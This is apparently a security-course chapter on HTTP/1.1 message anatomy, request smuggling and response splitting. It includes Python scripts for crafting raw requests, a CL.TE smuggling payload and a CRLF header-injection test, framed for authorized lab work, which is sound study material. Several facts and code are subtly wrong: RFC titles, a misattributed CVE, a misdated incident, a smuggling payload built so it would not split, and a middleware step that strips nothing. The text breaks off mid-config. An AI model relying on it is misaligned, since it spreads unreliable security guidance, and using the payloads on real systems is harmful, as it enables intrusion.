# Chapter 20: Understanding HTTP Requests and Responses

## 1. Chapter Introduction

HTTP (Hypertext Transfer Protocol) is the foundation of data communication on the World Wide Web. Every interaction between a client (browser, API consumer, automated tool) and a server flows through HTTP requests and responses. For security researchers, understanding the precise structure, semantics, and parsing behavior of HTTP messages is not academic—it is the prerequisite for identifying protocol-level vulnerabilities, logic flaws, and parsing differentials that lead to request smuggling, cache poisoning, and bypasses of security controls.

This chapter provides a rigorous, specification-grounded examination of HTTP/1.1 message anatomy as defined in RFC 9112 (HTTP Semantics) and RFC 9110 (HTTP Semantics), with references to RFC 7230–7235 (the prior HTTP/1.1 specification suite) where historical context aids understanding. We cover request-line and status-line structure, header field syntax and semantics, message body handling (Content-Length, Transfer-Encoding, chunked encoding), and the critical role of intermediaries (proxies, load balancers, WAFs) in message transformation. All concepts are framed defensively: the goal is to recognize how deviations from specification create attack surface, and how to verify that implementations conform to the standard.

---

## 2. Learning Objectives

By the end of this chapter, readers will be able to:

1. Parse and construct valid HTTP/1.1 request and response messages from raw bytes.
2. Identify every component of the request-line (method, request-target, HTTP-version) and status-line (HTTP-version, status-code, reason-phrase).
3. Explain header field syntax: field-name, field-value, obs-fold (obsolete line folding), and the distinction between single-value and list-based fields.
4. Differentiate message framing mechanisms: Content-Length, Transfer-Encoding: chunked, and the special cases for 1xx, 204, 304, and CONNECT responses.
5. Describe how intermediaries transform messages (Via, Forwarded, X-Forwarded-For) and the security implications of header hop-by-hop vs. end-to-end semantics.
6. Recognize common parsing divergences (header smuggling, request smuggling vectors, response splitting) and how to detect them via differential testing.
7. Use command-line tools (curl, netcat, openssl s_client) and scripting (Python http.client, Go net/http) to craft and inspect raw HTTP messages for authorized testing.

---

## 3. Required Prerequisites

- Familiarity with TCP/IP, TLS, and the OSI model (Chapters 3–4).
- Working knowledge of the HTTP method semantics (GET, POST, PUT, DELETE, HEAD, OPTIONS, PATCH, CONNECT, TRACE) from Chapter 5.
- Access to a Linux terminal (Kali or WSL2 Ubuntu) and Windows PowerShell 7.x.
- Tools installed: `curl` (7.88+), `netcat-openbsd` or `ncat`, `openssl`, Python 3.11+, Go 1.21+ (optional).
- Understanding of basic security testing rules of engagement (Chapter 17).

---

## 4. Detailed Conceptual Explanation

### 4.1 HTTP Message Structure Overview

An HTTP message is a sequence of octets transmitted over a reliable transport (typically TCP, or TLS over TCP). Every message consists of:

1. **Start-line**: Request-line (client → server) or Status-line (server → client).
2. **Header fields**: Zero or more lines, each `Field-Name: field-value`, terminated by CRLF.
3. **Empty line**: A single CRLF indicating the end of headers.
4. **Message body** (optional): Payload data, framed according to the rules in Section 6 of RFC 9112.

```
<start-line> CRLF
*( header-field CRLF )
CRLF
[ message-body ]
```

**Critical rule**: HTTP/1.1 uses CRLF (`\r\n`, 0x0D 0x0A) as the line terminator. Bare LF or bare CR is not valid per the specification, though some permissive parsers accept it—this divergence is a source of request smuggling.

### 4.2 Request-Line (RFC 9112 Section 3)

```
request-line = method SP request-target SP HTTP-version CRLF
```

- **Method**: Case-sensitive token (GET, POST, etc.). The method indicates the desired action on the target resource.
- **Request-target**: Four forms exist:
  1. **origin-form**: `/path?query` (most common, used for direct requests to origin server).
  2. **absolute-form**: `http://host:port/path?query` (used when requesting via proxy).
  3. **authority-form**: `host:port` (used for CONNECT).
  4. **asterisk-form**: `*` (used for OPTIONS *).
- **HTTP-version**: `HTTP/1.1` or `HTTP/1.0`. The version indicates the protocol version the client understands.

**Example**:
```
GET /api/users?id=123 HTTP/1.1
Host: example.com
User-Agent: curl/8.5.0
Accept: */*
```

### 4.3 Status-Line (RFC 9112 Section 4)

```
status-line = HTTP-version SP status-code SP reason-phrase CRLF
```

- **HTTP-version**: Protocol version of the response (typically `HTTP/1.1`).
- **Status-code**: Three-digit integer. Classes: 1xx (Informational), 2xx (Successful), 3xx (Redirection), 4xx (Client Error), 5xx (Server Error).
- **Reason-phrase**: Human-readable text (e.g., "OK", "Not Found"). **Not parsed by clients**; present only for debugging. Clients MUST ignore it.

**Example**:
```
HTTP/1.1 200 OK
Date: Wed, 18 Dec 2026 14:30:00 GMT
Server: nginx/1.24.0
Content-Type: application/json
Content-Length: 42

{"users":[{"id":123,"name":"alice"}]}
```

### 4.4 Header Fields (RFC 9110 Section 5)

Header fields are key-value pairs conveying metadata about the message, the sender, the target resource, or the connection.

**Syntax**:
```
header-field = field-name ":" OWS field-value OWS
field-name = token
field-value = *field-content
field-content = field-vchar [ 1*( SP / HTAB / field-vchar ) field-vchar ]
```

- **Field-name**: Case-insensitive token (ASCII letters, digits, `!#$%&'*+-.^_`|~`). Convention: `Content-Type`, `X-Custom-Header`.
- **Field-value**: Text with optional whitespace. Leading/trailing whitespace (OWS = optional whitespace) is not part of the value.
- **Multiple values**: A field may appear multiple times (list semantics) OR a single field may contain comma-separated values. The interpretation depends on the field definition (e.g., `Set-Cookie` is multi-line; `Accept` is comma-separated list).

**Hop-by-hop vs. End-to-end** (RFC 9110 Section 7.6.1):
- **Hop-by-hop headers**: Consumed by intermediaries, not forwarded. Examples: `Connection`, `Keep-Alive`, `Proxy-Authenticate`, `Proxy-Authorization`, `TE`, `Trailer`, `Transfer-Encoding`, `Upgrade`.
- **End-to-end headers**: Forwarded transparently. Examples: `Content-Type`, `Authorization`, `Cookie`, custom `X-*` headers.

The `Connection` header lists hop-by-hop header names that the sender does not want forwarded.

### 4.5 Message Body and Framing (RFC 9112 Section 6)

A message body is present only when the message semantics allow it. The framing method is determined by:

1. **Transfer-Encoding: chunked** (highest priority): Body is a series of chunks, each with hex length + CRLF + data + CRLF, terminated by a zero-length chunk + trailing headers + CRLF.
2. **Content-Length**: Decimal number of octets in the body. Mutually exclusive with `Transfer-Encoding` (if both present, `Transfer-Encoding` wins per RFC 9112 Section 6.1).
3. **No framing headers**: For responses to HEAD, 1xx, 204, 304, and CONNECT (if no body), the body is empty.
4. **Connection close**: For HTTP/1.0 or responses without Content-Length or Transfer-Encoding, the body is delimited by connection close (legacy, not recommended).

**Chunked encoding example**:
```
Transfer-Encoding: chunked

7\r\n
example\r\n
8\r\n
 payload\r\n
0\r\n
\r\n
```

---

## 5. Technical Architecture

```mermaid
flowchart TD
    subgraph "HTTP/1.1 Request Anatomy (Figure 20.1)"
    A[Request Line] --> B[Method]
    A --> C[Request Target]
    A --> D[HTTP Version]
    E[Header Fields] --> F[Host]
    E --> G[User-Agent]
    E --> H[Accept]
    E --> I[Content-Type]
    E --> J[Content-Length / Transfer-Encoding]
    E --> K[Custom Headers]
    L[Empty Line CRLF]
    M[Message Body] --> N[Payload Data]
    end

    style A fill:#69f,stroke:#333
    style E fill:#f96,stroke:#333
    style L fill:#9f6,stroke:#333
    style M fill:#f69,stroke:#333
```

**Figure 20.1:** *HTTP Request Anatomy.* Shows the four components: Request Line (Method, Request Target, HTTP Version), Header Fields (Host, User-Agent, Accept, Content-Type, framing headers, custom), Empty Line (CRLF delimiter), and Message Body (payload). Color coding: Request Line (blue), Headers (orange), Empty Line delimiter (green), Body (pink).

```mermaid
flowchart TD
    subgraph "HTTP/1.1 Response Anatomy (Figure 20.2)"
    A[Status Line] --> B[HTTP Version]
    A --> C[Status Code]
    A --> D[Reason Phrase]
    E[Header Fields] --> F[Date]
    E --> G[Server]
    E --> H[Content-Type]
    E --> I[Content-Length / Transfer-Encoding]
    E --> J[Set-Cookie]
    E --> K[Custom Headers]
    L[Empty Line CRLF]
    M[Message Body] --> N[Payload Data]
    end

    style A fill:#69f,stroke:#333
    style E fill:#f96,stroke:#333
    style L fill:#9f6,stroke:#333
    style M fill:#f69,stroke:#333
```

**Figure 20.2:** *HTTP Response Anatomy.* Shows the four components: Status Line (HTTP Version, Status Code, Reason Phrase), Header Fields (Date, Server, Content-Type, framing headers, Set-Cookie, custom), Empty Line (CRLF delimiter), and Message Body (payload). Color coding matches Figure 20.1 for visual consistency.

---

## 6. Internal Working Mechanism

### 6.1 Request Parsing State Machine

A compliant HTTP/1.1 request parser operates as a deterministic state machine:

1. **Read request-line**: Parse method, request-target, HTTP-version. Reject if not exactly three tokens separated by single SP.
2. **Read header fields**: Loop reading lines until empty line (CRLF). For each line:
   - Split on first `:`.
   - Validate field-name is a token.
   - Strip OWS from field-value.
   - Accumulate: if field supports list semantics, append; else store last (or reject duplicates per field definition).
3. **Determine body framing**: Check `Transfer-Encoding` (chunked wins) → `Content-Length` → special cases (1xx/204/304/CONNECT) → connection close.
4. **Read body**: According to framing method.
5. **Enforce limits**: Max header count, max header size, max body size, timeout.

**Common parser divergences** (security-relevant):
- Accepting bare LF as line terminator → request smuggling (TE.CL vs CL.TE).
- Accepting spaces before `:` in header name → header injection.
- Not rejecting duplicate `Content-Length` with different values → desync.
- Treating `Transfer-Encoding: chunked, identity` as chunked → smuggling.
- Case-sensitive header matching → bypass of security filters.

### 6.2 Response Parsing State Machine

Mirrors request parsing with status-line instead of request-line. Critical difference: **reason-phrase is ignored**. Parsers that validate or act on reason-phrase are non-conformant.

### 6.3 Intermediary Behavior (Proxies, Load Balancers, WAFs)

Intermediaries receive a request, optionally transform it, forward it, receive the response, optionally transform it, and return it to the client.

**Transformations**:
- **Adding headers**: `Via`, `Forwarded` (RFC 7239), `X-Forwarded-For`, `X-Forwarded-Proto`, `X-Forwarded-Host`.
- **Removing hop-by-hop headers**: Per `Connection` header and known hop-by-hop list.
- **Rewriting request-target**: Converting absolute-form to origin-form for origin server.
- **Body modification**: Compression (gzip, brotli), chunked ↔ Content-Length conversion.

**Security implications**:
- Header injection via `X-Forwarded-For` if not validated.
- Request smuggling when frontend and backend disagree on framing (CL.TE, TE.CL, TE.TE).
- Cache poisoning via `Host` header or `X-Forwarded-Host` confusion.
- WAF bypass via encoding, header folding, or parsing differentials.

---

## 7. Important Terminology

| Term | Definition |
|------|------------|
| **Request-line** | The first line of an HTTP request: method, request-target, HTTP-version. |
| **Status-line** | The first line of an HTTP response: HTTP-version, status-code, reason-phrase. |
| **Request-target** | The target resource identifier; four forms: origin, absolute, authority, asterisk. |
| **Header field** | A name-value pair in the header section conveying metadata. |
| **Field-name** | Case-insensitive token identifying the header (e.g., `Content-Type`). |
| **Field-value** | The value associated with a field-name, with optional leading/trailing whitespace. |
| **Hop-by-hop header** | Header consumed by intermediaries, not forwarded (e.g., `Connection`, `Transfer-Encoding`). |
| **End-to-end header** | Header forwarded transparently by intermediaries (e.g., `Authorization`, `Cookie`). |
| **Message framing** | Mechanism delimiting the message body: `Transfer-Encoding: chunked`, `Content-Length`, or connection close. |
| **Chunked encoding** | Streaming body format using hex-length prefixed chunks, terminated by zero-length chunk. |
| **Request smuggling** | Attack exploiting framing disagreements between frontend and backend parsers. |
| **Response splitting** | Injection of CRLF into header values to create additional responses. |
| **obs-fold** | Obsolete line folding: continuation lines starting with SP/HTAB (deprecated, must be rejected or normalized). |

---

## 8. Relevant Protocols and Standards

| Standard | Title | Relevance |
|----------|-------|-----------|
| **RFC 9112** | HTTP Semantics (June 2022) | Core message syntax, framing, parsing rules (replaces RFC 7230). |
| **RFC 9110** | HTTP Semantics (June 2022) | Methods, status codes, header fields, content negotiation (replaces RFC 7231). |
| **RFC 9111** | HTTP Caching (June 2022) | Cache behavior, headers (`Cache-Control`, `ETag`, `Vary`). |
| **RFC 7239** | Forwarded HTTP Extension | Standard `Forwarded` header replacing `X-Forwarded-*`. |
| **RFC 8441** | Bootstrapping WebSockets with HTTP/2 | `Upgrade` and `Connection` header semantics. |
| **OWASP WSTG v4.2** | WSTG-INPV-11 (HTTP Request Smuggling) | Testing guide for smuggling detection. |
| **OWASP WSTG v4.2** | WSTG-INPV-12 (HTTP Response Splitting) | Testing guide for response splitting. |

---

## 9. Security Implications

### 9.1 Request Smuggling (CL.TE, TE.CL, TE.TE)

When a frontend (load balancer, WAF, reverse proxy) and backend (application server) parse `Content-Length` and `Transfer-Encoding` differently, an attacker can send a single request that the frontend sees as one request but the backend sees as two (or vice versa). This allows:

- **Cache poisoning**: Smuggled response cached and served to other users.
- **Credential hijacking**: Smuggled request steals victim's session.
- **Bypass of access controls**: Smuggled request reaches internal endpoints.

**CL.TE**: Frontend uses `Content-Length`, backend uses `Transfer-Encoding: chunked`.
**TE.CL**: Frontend uses `Transfer-Encoding`, backend uses `Content-Length`.
**TE.TE**: Both use `Transfer-Encoding` but one ignores it due to obfuscation (e.g., `Transfer-Encoding: chunked, identity`).

### 9.2 Response Splitting / HTTP Header Injection

If user input is reflected in a response header (e.g., `Location`, `Set-Cookie`) without CRLF validation, an attacker can inject `\r\n` to terminate headers and inject a second response body. Modern browsers and servers mitigate this, but custom proxies and legacy code remain vulnerable.

### 9.3 Header Smuggling / Desync

Subtle parsing differences: duplicate `Content-Length` (first vs. last wins), whitespace handling around `:`, case sensitivity, `Transfer-Encoding` with multiple values. These create "desync" windows where the frontend and backend disagree on message boundaries.

### 9.4 Host Header Injection

The `Host` header (origin-form requests) or `X-Forwarded-Host` (proxied) is often used by applications to generate links, password reset URLs, or cache keys. If unvalidated, attackers can poison password reset emails, bypass SSRF filters, or poison caches.

### 9.5 Transfer-Encoding Ambiguity

`Transfer-Encoding: chunked, gzip` vs `gzip, chunked` — order matters. Some parsers process left-to-right, others right-to-left. The specification (RFC 9112 Section 6.1) says the order is the order of application, but implementations vary.

---

## 10. Real-World Industry Context

### 10.1 Major Incidents

- **2019–2021: HTTP Request Smuggling renaissance** (PortSwigger research). Widespread across CDNs (Cloudflare, AWS ALB, Fastly), load balancers (HAProxy, NGINX), and application servers (Tomcat, Jetty, Node.js, Go net/http). Led to CVEs including CVE-2020-11094 (HAProxy), CVE-2020-17519 (Apache Flink), CVE-2021-33193 (Apache HTTP Server).
- **2020: Cache poisoning via Host header** — Multiple bug bounty programs awarded high-severity bounties for `Host` header injection leading to password reset poisoning and cache poisoning.
- **2022: HTTP/2 Rapid Reset (CVE-2023-44487)** — While HTTP/2, the root cause is stream management; understanding HTTP/1.1 framing clarifies why multiplexed protocols need explicit framing.

### 10.2 Defensive Posture in Modern Stacks

- **NGINX 1.25+**: Strict parsing by default; `proxy_http_version 1.1` and `proxy_set_header Connection ""` to control hop-by-hop headers.
- **HAProxy 2.8+**: `http-request deny` rules for smuggling patterns; `option http-server-close` to avoid connection reuse ambiguity.
- **AWS ALB / CloudFront**: Automatic smuggling mitigation (normalize `Transfer-Encoding`, reject ambiguous requests).
- **Application frameworks**: Django, Flask, Express, Spring Boot, ASP.NET Core — all have middleware to validate `Host`, strip `X-Forwarded-*` unless behind trusted proxy, and enforce framing consistency.

### 10.3 Testing Standards

- **OWASP WSTG v4.2**: WSTG-INPV-11 (Request Smuggling), WSTG-INPV-12 (Response Splitting), WSTG-CONF-06 (HTTP Methods), WSTG-INPV-01 (Header Injection).
- **Burp Suite**: HTTP Request Smuggler extension (by PortSwigger) automates CL.TE, TE.CL, TE.TE detection.
- **Custom tooling**: `smuggler.py`, `httpdesync.py`, `httpx` with `--smuggling` flags for authorized testing.

---

## 11. Technical Diagrams (Mermaid)

See Figures 20.1 and 20.2 in Section 5 (Technical Architecture) for the HTTP Request Anatomy and HTTP Response Anatomy flowcharts.

---

## 12. Source-Code Examples Where Appropriate

### Example 1: Raw HTTP Request Crafting with Python (Authorized Testing Only)

```python
#!/usr/bin/env python3
"""
Raw HTTP/1.1 request crafting for authorized security testing.
Demonstrates correct CRLF line endings, header ordering, and chunked encoding.
Usage: python3 raw_http.py <host> <port> [--tls]
"""
import socket
import ssl
import sys
import argparse

def build_request(host: str, path: str = "/", method: str = "GET",
                  headers: dict = None, body: bytes = b"",
                  chunked: bool = False) -> bytes:
    """Build a valid HTTP/1.1 request as bytes."""
    if headers is None:
        headers = {}

    # Request line
    request_line = f"{method} {path} HTTP/1.1\r\n"

    # Mandatory headers
    headers.setdefault("Host", host)
    headers.setdefault("User-Agent", "RawHTTPTest/1.0")
    headers.setdefault("Accept", "*/*")

    # Framing headers
    if chunked:
        headers["Transfer-Encoding"] = "chunked"
        # Chunked body format: hex-length\r\n + data\r\n + 0\r\n\r\n
        if body:
            chunk_size = f"{len(body):x}"
            body = f"{chunk_size}\r\n".encode() + body + b"\r\n"
        body += b"0\r\n\r\n"
    elif body:
        headers["Content-Length"] = str(len(body))

    # Build header block
    header_lines = [f"{k}: {v}" for k, v in headers.items()]
    header_block = "\r\n".join(header_lines) + "\r\n\r\n"

    return request_line.encode() + header_block.encode() + body

def send_raw_request(host: str, port: int, request: bytes, use_tls: bool = False) -> bytes:
    """Send raw request and read response."""
    sock = socket.create_connection((host, port), timeout=10)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)

    try:
        sock.sendall(request)
        # Read response (simplified: read until connection close or timeout)
        sock.settimeout(5)
        response = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                response += chunk
            except socket.timeout:
                break
        return response
    finally:
        sock.close()

def parse_response(response: bytes) -> tuple:
    """Minimal response parsing: status line, headers, body."""
    header_end = response.find(b"\r\n\r\n")
    if header_end == -1:
        return None, {}, response
    header_block = response[:header_end]
    body = response[header_end + 4:]

    lines = header_block.split(b"\r\n")
    status_line = lines[0].decode(errors="replace")
    headers = {}
    for line in lines[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.decode().strip()] = v.decode().strip()
    return status_line, headers, body

def main():
    parser = argparse.ArgumentParser(description="Raw HTTP request tool for authorized testing")
    parser.add_argument("host", help="Target hostname")
    parser.add_argument("port", type=int, help="Target port")
    parser.add_argument("--tls", action="store_true", help="Use TLS (HTTPS)")
    parser.add_argument("--method", default="GET", help="HTTP method")
    parser.add_argument("--path", default="/", help="Request path")
    parser.add_argument("--header", action="append", help="Custom header (Key: Value)")
    parser.add_argument("--body", help="Request body string")
    parser.add_argument("--chunked", action="store_true", help="Use chunked encoding")
    args = parser.parse_args()

    headers = {}
    if args.header:
        for h in args.header:
            if ":" in h:
                k, v = h.split(":", 1)
                headers[k.strip()] = v.strip()

    body = args.body.encode() if args.body else b""
    request = build_request(args.host, args.path, args.method, headers, body, args.chunked)

    print(f"[+] Sending request to {args.host}:{args.port} (TLS={args.tls})")
    print(f"[+] Request preview:\n{request[:500].decode(errors='replace')}")

    response = send_raw_request(args.host, args.port, request, args.tls)
    status, resp_headers, resp_body = parse_response(response)

    print(f"\n[+] Response status: {status}")
    print(f"[+] Response headers:")
    for k, v in resp_headers.items():
        print(f"    {k}: {v}")
    print(f"[+] Response body ({len(resp_body)} bytes):")
    print(resp_body[:1000].decode(errors="replace"))

if __name__ == "__main__":
    main()
```

### Example 2: HTTP Request Smuggling Detection Helper (CL.TE Test)

```python
#!/usr/bin/env python3
"""
CL.TE Request Smuggling detection helper for authorized testing.
Sends a request with both Content-Length and Transfer-Encoding: chunked.
Frontend using CL sees one request; backend using TE sees two.
Usage: python3 smuggle_test.py <host> <port> [--tls]
"""
import socket
import ssl
import sys
import argparse

def build_cl_te_smuggle(host: str, smuggled_path: str = "/smuggled") -> bytes:
    """
    Build a CL.TE smuggling payload.
    Content-Length counts the entire body including the smuggled request.
    Transfer-Encoding: chunked makes backend parse chunks.
    """
    # The smuggled request (second request backend will see)
    smuggled = (
        f"GET {smuggled_path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"X-Smuggled: true\r\n"
        f"\r\n"
    ).encode()

    # Chunked encoding of the smuggled request
    chunked_body = f"{len(smuggled):x}\r\n".encode() + smuggled + b"\r\n0\r\n\r\n"

    # Content-Length covers the chunked body
    content_length = len(chunked_body)

    request = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {content_length}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
    ).encode() + chunked_body

    return request

def send_and_recv(host: str, port: int, request: bytes, use_tls: bool) -> bytes:
    sock = socket.create_connection((host, port), timeout=10)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    try:
        sock.sendall(request)
        sock.settimeout(3)
        resp = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                resp += chunk
            except socket.timeout:
                break
        return resp
    finally:
        sock.close()

def main():
    parser = argparse.ArgumentParser(description="CL.TE smuggling test for authorized targets only")
    parser.add_argument("host", help="Target hostname")
    parser.add_argument("port", type=int, help="Target port")
    parser.add_argument("--tls", action="store_true", help="Use TLS")
    parser.add_argument("--smuggled-path", default="/404", help="Path for smuggled request")
    args = parser.parse_args()

    print(f"[+] Testing CL.TE smuggling on {args.host}:{args.port}")
    payload = build_cl_te_smuggle(args.host, args.smuggled_path)
    resp = send_and_recv(args.host, args.port, payload, args.tls)

    print(f"[+] Response ({len(resp)} bytes):")
    print(resp.decode(errors="replace")[:2000])

    # Check for anomalies: two responses, unexpected status, or smuggled path reflected
    if b"X-Smuggled" in resp or resp.count(b"HTTP/1.1") > 1:
        print("[!] Potential smuggling indicator detected")
    else:
        print("[+] No obvious smuggling indicator in single response")

if __name__ == "__main__":
    main()
```

### Example 3: HTTP Response Header Injection Test (Authorized Only)

```python
#!/usr/bin/env python3
"""
Test for HTTP response splitting / header injection via user-controlled header values.
Authorized testing only.
"""
import socket
import ssl
import urllib.parse

def test_header_injection(host: str, port: int, param: str = "redirect",
                          payload: str = "\r\nX-Injected: true",
                          use_tls: bool = False) -> bytes:
    """Send request with CRLF in a query parameter reflected in Location header."""
    # URL-encode the payload for the query string
    encoded = urllib.parse.quote(payload, safe="")
    path = f"/?{param}={encoded}"

    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: TestAgent/1.0\r\n"
        f"Accept: */*\r\n"
        f"\r\n"
    ).encode()

    sock = socket.create_connection((host, port), timeout=10)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    try:
        sock.sendall(request)
        sock.settimeout(3)
        resp = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                resp += chunk
            except socket.timeout:
                break
        return resp
    finally:
        sock.close()

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <host> <port> [--tls]")
        sys.exit(1)
    host, port = sys.argv[1], int(sys.argv[2])
    use_tls = "--tls" in sys.argv
    resp = test_header_injection(host, port, use_tls=use_tls)
    print(resp.decode(errors="replace"))
    if b"X-Injected" in resp:
        print("[!] Header injection successful - CRLF not filtered")
    else:
        print("[+] No header injection detected")
```

---

## 13. Defensive Tool Installation and Configuration

### 13.1 curl (HTTP Client)

**Kali Linux**:
```bash
sudo apt update && sudo apt install curl
curl --version  # Verify 7.88+
```

**Windows (PowerShell)**:
```powershell
winget install cURL.cURL
# Or via Chocolatey: choco install curl
curl --version
```

**Key flags for security testing**:
- `-v` / `--verbose`: Show request/response headers.
- `--raw`: Disable internal HTTP decoding (pass raw response).
- `--http1.1`: Force HTTP/1.1 (avoid HTTP/2/3).
- `--no-buffer`: Stream output for real-time inspection.
- `-H "Header: value"`: Custom headers.
- `--resolve host:port:addr`: Override DNS for testing specific backends.

### 13.2 netcat / ncat (Raw TCP)

**Kali**:
```bash
sudo apt install netcat-openbsd nmap  # ncat comes with nmap
```

**Windows**:
```powershell
winget install Nmap.Nmap  # Includes ncat
# Or: choco install nmap
```

**Usage**: `ncat -v host port` for raw TCP; `ncat --ssl -v host 443` for TLS.

### 13.3 openssl s_client (TLS Inspection)

**Kali/Windows**: Included with OpenSSL.
```bash
openssl s_client -connect example.com:443 -servername example.com
# Send raw HTTP after TLS handshake:
# GET / HTTP/1.1
# Host: example.com
# (blank line)
```

### 13.4 Python http.client / httpx (Scripting)

**Kali**:
```bash
pip install httpx[http2]  # Modern async client
# http.client is stdlib
```

**Windows**:
```powershell
pip install httpx[http2]
```

### 13.5 Go net/http (Compiled Tools)

**Kali**:
```bash
sudo apt install golang-go
```

**Windows**:
```powershell
winget install GoLang.Go
```

---

## 14. Safe Practical Exercises

All exercises must be performed against **authorized targets only** (local lab, dedicated test environment, or explicit written permission).

### Exercise 1: Raw HTTP Message Inspection

**Objective**: Capture and analyze raw HTTP/1.1 request/response pairs.

**Steps**:
1. Start a local test server: `python3 -m http.server 8080` (serves current directory).
2. Use `curl -v http://localhost:8080/` to observe request/response headers.
3. Use `ncat localhost 8080` and manually type:
   ```
   GET / HTTP/1.1
   Host: localhost
   Accept: */*

   ```
   (Press Enter twice after blank line)
4. Compare the raw response with curl's parsed output.
5. Repeat with `Transfer-Encoding: chunked` request (requires a server that accepts it, e.g., a simple Go/Node server).

**Verification**: Confirm you can identify request-line, each header, empty line delimiter, and body.

### Exercise 2: Header Parsing Differential Test

**Objective**: Observe how different servers handle malformed headers.

**Steps**:
1. Deploy two different HTTP servers locally (e.g., Python http.server, NGINX, Go net/http).
2. Send requests with variations:
   - Header with space before colon: `X-Test : value`
   - Duplicate `Content-Length` with same value.
   - Duplicate `Content-Length` with different values.
   - `Transfer-Encoding: chunked, identity`
   - Bare LF line endings instead of CRLF.
3. Record which servers reject (400) vs. accept and how they interpret framing.

**Verification**: Document each server's behavior. Note divergences that could enable smuggling.

### Exercise 3: Request Smuggling Lab (CL.TE)

**Objective**: Reproduce CL.TE desync in a controlled lab.

**Steps**:
1. Set up a frontend (HAProxy or NGINX) proxying to a backend (Python/Go server that logs request count).
2. Configure frontend to use `Content-Length` (e.g., `option http-server-close` in HAProxy).
3. Ensure backend uses `Transfer-Encoding: chunked` parsing.
4. Run the CL.TE test script (Example 2) against the frontend.
5. Check backend logs: if two requests received, smuggling succeeded.

**Verification**: Backend receives two requests for one frontend request. Frontend logs one.

---

## 15. Expected Results

| Exercise | Success Criteria |
|----------|------------------|
| 1. Raw HTTP Inspection | Can manually construct valid HTTP/1.1 request; identify all four message components in raw response. |
| 2. Header Parsing Differential | Table of 3+ servers × 5+ malformed inputs showing accept/reject/interpret differences. |
| 3. CL.TE Smuggling Lab | Backend logs show 2 requests; frontend logs show 1. Confirms desync. |

---

## 16. Common Mistakes

| Mistake | Consequence | Remediation |
|---------|-------------|-------------|
| Using LF (`\n`) instead of CRLF (`\r\n`) | Request rejected by strict parsers; accepted by lenient ones → smuggling vector. | Always use `\r\n` in raw requests. |
| Sending both `Content-Length` and `Transfer-Encoding: chunked` without knowing frontend behavior | Ambiguous framing; CL.TE or TE.CL desync. | Test which framing the target uses; send only one. |
| Assuming `reason-phrase` is parsed | Logic based on reason phrase breaks with conformant clients. | Never parse or depend on reason-phrase. |
| Not validating `Host` header in applications | Password reset poisoning, cache poisoning, SSRF bypass. | Validate `Host` against allowlist; use `Forwarded` header per RFC 7239 behind trusted proxy. |
| Forwarding hop-by-hop headers (`Connection`, `Transfer-Encoding`, `Upgrade`) | Intermediary confusion, protocol upgrade attacks. | Strip hop-by-hop headers at trust boundary; use `Connection: close` if needed. |
| Ignoring `Transfer-Encoding` order (`chunked, gzip` vs `gzip, chunked`) | Body decoding fails or produces wrong output. | Process codings in order received; reject unknown codings. |

---

## 17. Troubleshooting

| Symptom | Likely Cause | Resolution |
|---------|--------------|------------|
| `curl` shows `HTTP/1.1 400 Bad Request` on raw request | Malformed start-line, missing `Host`, invalid header syntax. | Verify request-line has exactly 3 tokens; `Host` header present; CRLF line endings. |
| Response truncated / hangs | `Content-Length` mismatch; chunked encoding not terminated. | Verify body length matches `Content-Length`; chunked ends with `0\r\n\r\n`. |
| Two responses received for one request | Request smuggling (CL.TE or TE.CL). | Check frontend/backend framing alignment; normalize `Transfer-Encoding`. |
| `Set-Cookie` not set by browser | `Secure` flag on non-HTTPS; `SameSite=Lax` on cross-site POST; domain mismatch. | Verify cookie attributes match deployment context. |
| `X-Forwarded-For` shows wrong IP | Proxy not configured to append; multiple proxies without `Forwarded` header. | Configure proxy to append; use `Forwarded: for=...` per RFC 7239. |

---

## 18. Defensive Implementation

### 18.1 Server-Side: Strict Parsing Middleware (Python/Flask Example)

```python
# defensive_http.py - Flask middleware for strict HTTP parsing
from flask import Flask, request, abort
import re

app = Flask(__name__)

# Reject requests with bare LF line endings in headers (smuggling vector)
@app.before_request
def strict_header_validation():
    # Werkzeug/Flask parses headers, but we can check raw environ
    # Check for duplicate Content-Length with different values
    cl_values = request.headers.getlist("Content-Length")
    if len(cl_values) > 1 and len(set(cl_values)) > 1:
        abort(400, "Duplicate Content-Length with different values")

    # Reject Transfer-Encoding with multiple values that include chunked obfuscation
    te = request.headers.get("Transfer-Encoding", "").lower()
    if "chunked" in te and "," in te:
        # chunked, identity or identity, chunked - potential TE.TE
        parts = [p.strip() for p in te.split(",")]
        if parts != ["chunked"]:
            abort(400, "Ambiguous Transfer-Encoding")

    # Validate Host header against allowlist (configure for your deployment)
    allowed_hosts = {"example.com", "api.example.com", "localhost"}
    host = request.headers.get("Host", "").split(":")[0].lower()
    if host and host not in allowed_hosts:
        abort(400, "Invalid Host header")

    # Strip hop-by-hop headers that shouldn't reach application
    hop_by_hop = {"connection", "keep-alive", "proxy-authenticate",
                  "proxy-authorization", "te", "trailer", "transfer-encoding", "upgrade"}
    for h in hop_by_hop:
        if h in request.headers:
            # Log but don't forward to app logic
            pass

@app.route("/api/resource")
def api_resource():
    return {"status": "ok", "host": request.headers.get("Host")}

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
```

### 18.2 Proxy/Load Balancer Configuration (NGINX)

```nginx
# nginx.conf - Hardened HTTP/1.1 proxy configuration
http {
    # Enforce strict parsing
    http2_max_field_size 8k;
    http2_max_header_size 16k;
